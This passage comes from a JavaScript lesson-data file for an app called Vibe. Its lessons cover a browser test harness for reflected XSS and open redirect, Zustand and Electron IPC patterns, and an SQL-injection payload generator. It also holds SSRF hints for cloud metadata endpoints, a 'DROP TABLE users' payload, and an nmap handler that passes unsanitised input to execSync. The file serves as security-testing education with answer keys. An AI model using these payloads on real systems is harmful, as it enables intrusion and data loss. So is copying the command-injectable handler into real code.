    codeExample: "// Script pattern for Vibe's browser verification workflow\n\nconst testCases = [\n  {\n    name: 'Reflected XSS in search',\n    url: 'http://localhost:3000/search?q=<script>window.__xss=true</script>',\n    check: async (page) => {\n      return await page.evaluate(() => window.__xss === true);\n    },\n  },\n  {\n    name: 'Open redirect',\n    url: 'http://localhost:3000/redirect?url=http://evil.com',\n    check: async (page) => {\n      return page.url().includes('evil.com');\n    },\n  },\n];\n\nasync function runTests(browser) {\n  const results = [];\n  for (const test of testCases) {\n    const page = await browser.newPage();\n    await page.goto(test.url, { waitUntil: 'networkidle0' });\n    const vulnerable = await test.check(page);\n    results.push({ name: test.name, vulnerable });\n    await page.close();\n  }\n  return results;\n}",
    codeLanguage: "javascript",
    quiz: {
    question: "Which Vibe tool navigates to a URL for browser-based verification?",
    options: ["browser_click", "browser_navigate", "browser_type", "browser_inspect"],
    correct: 1,
    explanation: "browser_navigate is the Vibe tool that loads a URL in the Puppeteer-controlled browser for verification and testing.",
  },
    challenge: {
    description: "Write a test case object that checks if a page is vulnerable to clickjacking by verifying the X-Frame-Options header is missing.",
    starterCode: "const clickjackTest = {\n  name: 'Clickjacking check',\n  url: 'http://localhost:3000',\n  check: async (page) => {\n    // TODO: Get the response headers\n    // TODO: Check if X-Frame-Options is missing\n    // TODO: Return true if vulnerable\n  },\n};",
    language: "javascript",
    hints: ["Use page.goto() and capture the response object it returns", "Check response.headers() for 'x-frame-options'", "The page is vulnerable if the header is missing or not set to DENY/SAMEORIGIN"],
    xpReward: 100,
  },
    xpReward: 50,
  },
  ],
},
  {
  id: "js-m2",
  title: "Vibe Frontend Patterns",
  description: "Write JavaScript following Vibe's own renderer patterns.",
  lessons: [
  {
    id: "js-m2-l1",
    title: "React State Patterns",
    theory: "Vibe's renderer uses React with Zustand for state management. Understanding these patterns helps you extend Vibe or write similar applications. Vibe's stores follow a consistent pattern: interface definition, create() with persist middleware, state + actions in one object. The orchestratorStore is the most complex example with sessions, messages, streaming state, tool calls, and model assignments all in one store.",
    codeExample: "// Vibe-style Zustand store pattern (simplified)\nimport { create } from 'zustand';\nimport { persist } from 'zustand/middleware';\n\nconst useMyStore = create(\n  persist(\n    (set, get) => ({\n      items: [],\n      isLoading: false,\n      \n      addItem: (item) => set((state) => ({\n        items: [...state.items, item]\n      })),\n      \n      removeItem: (id) => set((state) => ({\n        items: state.items.filter(i => i.id !== id)\n      })),\n      \n      fetchItems: async () => {\n        set({ isLoading: true });\n        const result = await window.electronAPI.getItems();\n        set({ items: result.items, isLoading: false });\n      },\n    }),\n    { name: 'my-store' }\n  )\n);",
    codeLanguage: "javascript",
    quiz: {
    question: "What state management library does Vibe's renderer use?",
    options: ["Redux", "MobX", "Zustand", "Recoil"],
    correct: 2,
    explanation: "Vibe uses Zustand for all renderer-side state management, with the persist middleware for localStorage persistence.",
  },
    challenge: {
    description: "Write a Zustand store that tracks a list of scan results with add, remove, and clear actions.",
    starterCode: "import { create } from 'zustand';\n\nconst useScanStore = create((set) => ({\n  results: [],\n  // TODO: addResult(result) - append to results array\n  // TODO: removeResult(id) - filter out by id\n  // TODO: clearResults() - reset to empty array\n}));",
    language: "javascript",
    hints: ["Use set((state) => ({ results: [...state.results, result] })) for addResult", "Use filter to remove by id: state.results.filter(r => r.id !== id)", "clearResults just needs set({ results: [] })"],
    xpReward: 100,
  },
    xpReward: 45,
  },
  {
    id: "js-m2-l2",
    title: "Electron IPC Communication",
    theory: "Vibe is an Electron app. The renderer (React UI) talks to the main process (Node.js) via IPC. The pattern: main process registers handlers with `ipcMain.handle()`, preload.ts exposes them via `contextBridge.exposeInMainWorld()`, and the renderer calls `window.electronAPI.methodName()`. Every Vibe feature from file reads to AI streaming follows this exact pattern. Understanding it is essential for extending Vibe.",
    codeExample: "// Main process (ipc.ts pattern)\nconst { ipcMain } = require('electron');\n\nipcMain.handle('scan:run-nmap', async (_event, target, ports) => {\n  try {\n    const { execSync } = require('child_process');\n    const result = execSync(`nmap -sV -p ${ports} ${target}`, { encoding: 'utf-8' });\n    return { success: true, output: result };\n  } catch (err) {\n    return { success: false, error: err.message };\n  }\n});\n\n// Preload (preload.ts pattern)\nconst { contextBridge, ipcRenderer } = require('electron');\ncontextBridge.exposeInMainWorld('electronAPI', {\n  runNmap: (target, ports) => ipcRenderer.invoke('scan:run-nmap', target, ports),\n});\n\n// Renderer (component pattern)\nconst result = await window.electronAPI.runNmap('192.168.1.1', '1-1000');",
    codeLanguage: "javascript",
    quiz: {
    question: "What Electron API does Vibe use to expose main process functions to the renderer?",
    options: ["ipcRenderer.send", "contextBridge.exposeInMainWorld", "remote.require", "BrowserWindow.webContents"],
    correct: 1,
    explanation: "Vibe uses contextBridge.exposeInMainWorld() in preload.ts to safely expose IPC methods to the renderer as window.electronAPI.",
  },
    challenge: {
    description: "Write the three-layer IPC pattern (main handler, preload binding, renderer call) for a function that checks if a file exists.",
    starterCode: "// Main process handler\n// TODO: ipcMain.handle for 'file:check-exists'\n\n// Preload binding\n// TODO: contextBridge expose fileExists\n\n// Renderer usage\n// TODO: call window.electronAPI.fileExists(path)",
    language: "javascript",
    hints: ["Main: ipcMain.handle('file:check-exists', async (_e, path) => { ... })", "Preload: fileExists: (path) => ipcRenderer.invoke('file:check-exists', path)", "Use fs.existsSync or fs.access to check the file in the main handler"],
    xpReward: 100,
  },
    xpReward: 45,
  },
  {
    id: "js-m2-l3",
    title: "Security Payload Generators",
    theory: "Vibe's Security Dashboard includes payload generators for various attack types. Writing JavaScript payload generators that output structured data for the dashboard helps extend Vibe's security capabilities. The pattern: generate payloads programmatically, categorize by type and severity, and output in a format the Probes panel can consume. This mirrors how Vibe's built-in 154 payloads are structured in the data layer.",
    codeExample: "// Payload generator matching Vibe's SecurityRedTeamPayload structure\nfunction generateSQLiPayloads(targetParam) {\n  const payloads = [\n    { technique: 'Union-based', payload: `${targetParam}' UNION SELECT 1,2,3--` },\n    { technique: 'Boolean-based', payload: `${targetParam}' AND 1=1--` },\n    { technique: 'Time-based', payload: `${targetParam}' AND SLEEP(5)--` },\n    { technique: 'Error-based', payload: `${targetParam}' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--` },\n    { technique: 'Stacked', payload: `${targetParam}'; DROP TABLE users--` },\n  ];\n  \n  return payloads.map((p, i) => ({\n    id: `sqli_${i}`,\n    category: 'web',\n    subcategory: 'sql-injection',\n    technique: p.technique,\n    payload: p.payload,\n    severity: p.technique === 'Stacked' ? 'critical' : 'high',\n    notes: `Test ${p.technique} SQLi on parameter: ${targetParam}`,\n  }));\n}\n\nconst payloads = generateSQLiPayloads('id');\nconsole.log(JSON.stringify(payloads, null, 2));",
    codeLanguage: "javascript",
    quiz: {
    question: "What structure do Vibe's Red Team Probes payloads follow?",
    options: ["Plain text strings", "SecurityRedTeamPayload with id, category, technique, severity", "Markdown files", "YAML configuration"],
    correct: 1,
    explanation: "Each payload in Vibe follows the SecurityRedTeamPayload interface with id, category, subcategory, technique, payload, severity, and notes fields.",
  },
    challenge: {
    description: "Write a generator function that creates 3 SSRF payloads targeting common cloud metadata endpoints.",
    starterCode: "function generateSSRFPayloads() {\n  // TODO: Create payloads targeting AWS, GCP, and Azure metadata\n  // TODO: Return array matching SecurityRedTeamPayload structure\n  // TODO: Set severity to 'critical' for all\n}",
    language: "javascript",
    hints: ["AWS metadata: http://169.254.169.254/latest/meta-data/", "GCP metadata: http://metadata.google.internal/computeMetadata/v1/", "Azure metadata: http://169.254.169.254/metadata/instance?api-version=2021-02-01"],
    xpReward: 100,
  },
    xpReward: 45,
  },
  ],
},
  ],
},
];

// Import and append hand-written language tracks
import { GO_TRACK, TYPESCRIPT_TRACK, RUST_TRACK } from './tracks-batch1';
import { C_TRACK, CPP_TRACK, SQL_TRACK } from './tracks-batch2';
import { BASH_TRACK, ASSEMBLY_TRACK } from './tracks-batch3';

TRACKS.push(GO_TRACK, TYPESCRIPT_TRACK, RUST_TRACK, C_TRACK, CPP_TRACK, SQL_TRACK, BASH_TRACK, ASSEMBLY_TRACK);
